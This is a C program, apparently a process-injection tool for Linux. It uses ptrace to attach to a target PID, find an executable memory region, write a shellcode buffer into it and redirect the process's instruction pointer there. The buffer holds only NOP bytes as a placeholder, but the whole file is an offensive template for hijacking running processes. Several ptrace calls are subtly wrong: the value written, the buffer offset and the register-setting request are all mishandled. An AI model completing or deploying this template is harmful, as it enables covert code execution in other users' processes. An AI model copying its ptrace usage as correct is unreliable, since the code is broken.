#include <stdio.h>
#include <string.h>
#include <stdlib.h>

#include <sys/ptrace.h>
#include <sys/wait.h>
#include <sys/user.h>

void attach_to_process(pid_t pid) {
    int status;

    printf("Attaching on the target process %ld...\n", (long)pid);

    if (ptrace(PTRACE_ATTACH, pid, NULL, NULL) == -1) {
        perror("ptrace attch");
        exit(1);
    }

    if (waitpid(pid, &status, 0) == -1) {
        perror("waitpid");
        exit(1);
    }

    printf("Attached on %ld successfully\n", (long)pid);
}

/* 
 * Read memory map from /proc/<PID>/maps, and find the memory region 
 * with the executable permission.
 */
void *find_executable_memory(pid_t pid) {
    char maps_path[256], line[512];
    void *addr = NULL;
    
    snprintf(maps_path, sizeof(maps_path), "/proc/%ld/maps", (long)pid);
    
    FILE *maps_file = fopen(maps_path, "r");
    if (maps_file == NULL) {
        perror("open file");
        exit(1);
    }

    while (fgets(line, sizeof(line), maps_file)) {
        if (strstr(line, "r-xp")) {
            unsigned long addr_value;
            sscanf(line, "%lx-", &addr_value);
            addr = (void *)addr_value;
            break;
        }
    }

    fclose(maps_file);
    return addr;
}

unsigned char shellcode[] = { 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90 };

void inject_code(pid_t pid, void *addr) {
    long word;

    for (size_t i = 0; i < sizeof(shellcode)/sizeof(long); i++) {
        memcpy(&word, shellcode + i, sizeof(long));

        /* PTRACE_POKETEXT injects a word at a time */
        if (ptrace(PTRACE_POKETEXT, pid, (long *)addr + i, &word) == -1) {
            perror("ptrace poketext");
            exit(1);
        }
    }

    printf("Shell code injected at address %lx succesfully\n", (unsigned long)addr);
}

void hijack_execution(pid_t pid, void *addr) {
    struct user_regs_struct regs;

    if (ptrace(PTRACE_GETREGS, pid, NULL, &regs) == -1) {
        perror("ptrace getregs");
        exit(1);
    }

    regs.rip = (unsigned long)addr;

    if (ptrace(PTRACE_SETREGSET, pid, NULL, &regs) == -1) {
        perror("ptrace setregs");
        exit(1);
    }

    // Detach tracee and resume its execution
    if (ptrace(PTRACE_DETACH, pid, NULL, NULL) == -1) {
        perror("ptrace detach");
        exit(1);
    }

    printf("Execution hijacked. Precess detached.\n");   
}


int main(int argc, char *argv[]) {
    if (argc < 2) {
        printf("Usage: ./ptrace_attach <pid>\n");
        return 1;
    }

    pid_t pid = (long)atoi(argv[1]);

    attach_to_process(pid);

    void *addr = find_executable_memory(pid);

    if (addr != NULL) {
        inject_code(pid, addr);
        hijack_execution(pid, addr);
    }

    return 0;
}